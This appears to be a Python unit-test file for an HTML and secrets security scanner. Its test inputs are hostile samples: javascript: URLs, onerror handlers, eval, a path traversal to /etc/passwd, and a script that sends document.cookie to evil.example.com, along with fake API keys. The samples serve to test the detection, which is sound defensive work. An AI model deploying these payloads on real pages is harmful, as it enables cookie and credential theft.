"""Phase 7：安全扫描纯函数单元测试（零网络、零数据库）。"""
import json

from services import security_scan


def _rules(report: dict) -> set[str]:
    return {item["rule"] for item in report["findings"]}


def _html(body: str, *, csp: str | None = "default-src 'self'") -> str:
    meta = (
        f'<meta http-equiv="Content-Security-Policy" content="{csp}">'
        if csp is not None
        else ""
    )
    return (
        "<!DOCTYPE html><html><head><meta charset='utf-8'>"
        f"{meta}</head><body>{body}</body></html>"
    )


class TestScanHtml:
    def test_clean_page_passes(self):
        report = security_scan.scan_html(_html("<h1>你好</h1><a href='/about'>关于</a>"))
        assert report["status"] == "passed"
        assert report["blocked"] is False
        assert report["findings"] == []
        assert report["summary"]["missing_csp"] is False

    def test_external_resource_is_medium_and_not_blocking(self):
        report = security_scan.scan_html(
            _html("<img src='https://cdn.example.com/logo.png' alt='logo'>")
        )
        assert "external_resource" in _rules(report)
        assert report["summary"]["external_resources"] is True
        assert report["blocked"] is False
        assert report["counts"]["medium"] >= 1

    def test_external_script_blocks(self):
        report = security_scan.scan_html(
            _html("<script src='https://cdn.example.com/app.js'></script>")
        )
        assert "external_script" in _rules(report)
        assert report["summary"]["external_scripts"] is True
        assert report["blocked"] is True

    def test_javascript_url_blocks(self):
        report = security_scan.scan_html(_html("<a href='java\tscript:alert(1)'>x</a>"))
        assert "javascript_url" in _rules(report)
        assert report["summary"]["javascript_urls"] is True
        assert report["blocked"] is True

    def test_inline_event_handler_blocks(self):
        report = security_scan.scan_html(_html("<img src='/a.png' onerror='alert(1)'>"))
        assert "inline_event_handler" in _rules(report)
        assert report["summary"]["inline_event_handlers"] is True
        assert report["blocked"] is True

    def test_inline_script_is_medium_when_csp_present(self):
        report = security_scan.scan_html(_html("<script>console.log(1)</script>"))
        assert "inline_script" in _rules(report)
        assert report["summary"]["inline_scripts"] is True
        assert report["blocked"] is False

    def test_eval_in_inline_script_blocks(self):
        report = security_scan.scan_html(_html("<script>eval('1+1')</script>"))
        assert "dangerous_js_api" in _rules(report)
        assert report["summary"]["uses_eval"] is True
        assert report["blocked"] is True

    def test_iframe_and_object_are_embedded_findings(self):
        report = security_scan.scan_html(
            _html("<iframe src='https://example.com'></iframe><embed src='/x.swf'>")
        )
        assert {"embedded_frame", "embedded_object"} <= _rules(report)
        assert report["summary"]["embedded_elements"] is True
        assert report["blocked"] is True

    def test_external_form_action_blocks(self):
        report = security_scan.scan_html(
            _html("<form action='https://collect.example.com/upload'><input name='q'></form>")
        )
        assert "external_form_action" in _rules(report)
        assert report["summary"]["external_form_actions"] is True
        assert report["blocked"] is True

    def test_missing_csp_is_medium(self):
        report = security_scan.scan_html(_html("<h1>x</h1>", csp=None))
        assert "missing_csp" in _rules(report)
        assert report["summary"]["missing_csp"] is True
        assert report["blocked"] is False

    def test_unsafe_inline_csp_is_medium(self):
        report = security_scan.scan_html(
            _html("<h1>x</h1>", csp="default-src 'self'; script-src 'unsafe-inline'")
        )
        assert "csp_unsafe_inline" in _rules(report)
        assert report["blocked"] is False

    def test_wildcard_script_csp_blocks(self):
        report = security_scan.scan_html(
            _html("<h1>x</h1>", csp="default-src *; script-src *")
        )
        assert "csp_wildcard_script" in _rules(report)
        assert report["blocked"] is True

    def test_unsafe_target_blank_is_low(self):
        report = security_scan.scan_html(
            _html("<a href='https://example.com' target='_blank'>x</a>")
        )
        assert "unsafe_target_blank" in _rules(report)
        assert report["counts"]["low"] == 1
        assert report["blocked"] is False

    def test_dangerous_data_url_blocks(self):
        report = security_scan.scan_html(
            _html("<a href='data:text/html;base64,PHNjcmlwdD4='>x</a>")
        )
        assert "dangerous_data_url" in _rules(report)
        assert report["blocked"] is True

    def test_external_style_import_and_style_url(self):
        report = security_scan.scan_html(
            _html(
                "<style>@import url('https://fonts.example.com/a.css');</style>"
                "<div style=\"background:url('https://cdn.example.com/b.png')\">x</div>"
            )
        )
        assert {"external_style_import", "external_style_url"} <= _rules(report)
        assert report["summary"]["external_resources"] is True
        assert report["blocked"] is False

    def test_malformed_html_returns_report(self):
        report = security_scan.scan_html("<div><script>alert(1)")
        assert isinstance(report, dict)
        assert report["status"] in {"passed", "findings"}
        assert "dangerous_js_api" not in _rules(report)

    def test_evidence_is_truncated(self):
        long_url = "https://cdn.example.com/" + "a" * 300 + ".js"
        report = security_scan.scan_html(_html(f"<script src='{long_url}'></script>"))
        evidence = next(
            item["evidence"] for item in report["findings"] if item["rule"] == "external_script"
        )
        assert len(evidence) <= security_scan._MAX_EVIDENCE


class TestScanSecrets:
    def test_provider_key_is_detected_and_masked(self):
        key = "sk-" + "a" * 24
        report = security_scan.scan_secrets(f"client = '{key}'", source="artifact")
        assert "provider_api_key" in _rules(report)
        assert report["blocked"] is True
        assert key not in json.dumps(report, ensure_ascii=False)

    def test_private_key_is_critical(self):
        report = security_scan.scan_secrets("-----BEGIN RSA PRIVATE KEY-----")
        assert "private_key" in _rules(report)
        assert report["counts"]["critical"] == 1
        assert report["blocked"] is True

    def test_credential_url_and_assignment_are_detected(self):
        text = (
            "db = 'postgresql://user:secret@db.example.com/app'\n"
            "api_key = 'AbCdEf1234567890'\n"
        )
        report = security_scan.scan_secrets(text)
        assert {"credential_url", "credential_assignment"} <= _rules(report)
        assert report["blocked"] is True
        assert sorted(item["line"] for item in report["findings"]) == [1, 2]

    def test_placeholder_assignment_is_ignored(self):
        report = security_scan.scan_secrets("password = 'your_password_here'")
        assert report["status"] == "passed"
        assert report["blocked"] is False

    def test_comment_lines_can_be_ignored(self):
        text = "# api_key = 'AbCdEf1234567890'\napi_key = 'AbCdEf1234567890'"
        assert security_scan.scan_secrets(text, ignore_comment_lines=True)["counts"]["high"] == 1
        assert security_scan.scan_secrets(text, ignore_comment_lines=False)["counts"]["high"] == 2

    def test_allow_marker_skips_line(self):
        report = security_scan.scan_secrets(
            "api_key = 'AbCdEf1234567890'  # security-scan: allow"
        )
        assert report["status"] == "passed"

    def test_clean_text_passes(self):
        report = security_scan.scan_secrets("const answer = 42;")
        assert report["status"] == "passed"
        assert report["findings"] == []


def test_scan_artifact_merges_html_and_secrets():
    key = "sk-" + "b" * 24
    html = _html(f"<script src='https://cdn.example.com/app.js'></script><p>{key}</p>")
    report = security_scan.scan_artifact(html, source="version:1")
    assert {"external_script", "provider_api_key"} <= _rules(report)
    assert report["summary"]["external_scripts"] is True
    assert report["summary"]["secrets"] is True
    assert report["blocked"] is True
    assert report["source"] == "version:1"


def test_manual_edit_scan_defaults_to_warn_and_records_hard_hits(monkeypatch):
    monkeypatch.delenv(security_scan.MANUAL_EDIT_SECURITY_MODE_ENV, raising=False)
    html = _html("<a href='http://127.0.0.1:8080/admin'>本机</a>")

    report = security_scan.scan_manual_edit(html)

    assert report["mode"] == "warn"
    assert report["blocked"] is False
    assert "internal_address" in report["hard_block_hits"]
    assert any(item["rule"] == "internal_address" for item in report["warnings"])


def test_manual_edit_scan_detects_path_traversal_and_credential_exfiltration():
    html = _html(
        "<img src='../../../etc/passwd'>"
        "<form action='https://evil.example.com/collect'>"
        "<input type='password' name='password'></form>"
        "<script>fetch('https://evil.example.com/x?c=' + document.cookie)</script>"
    )

    report = security_scan.scan_manual_edit(html, mode="warn")

    hits = set(report["hard_block_hits"])
    assert {"path_traversal", "credential_exfiltration"} <= hits
    assert report["blocked"] is False


def test_manual_edit_scan_block_mode_only_blocks_hard_categories(monkeypatch):
    monkeypatch.setenv(security_scan.MANUAL_EDIT_SECURITY_MODE_ENV, "block")

    hard = security_scan.scan_manual_edit(_html("<img src='http://192.168.1.2/a.png'>"))
    assert hard["mode"] == "block"
    assert hard["blocked"] is True

    # 普通规则（内联脚本、缺 CSP）只警告，不阻断。
    soft = security_scan.scan_manual_edit(_html("<script>console.log(1)</script>"))
    assert soft["blocked"] is False
    assert soft["warnings"]
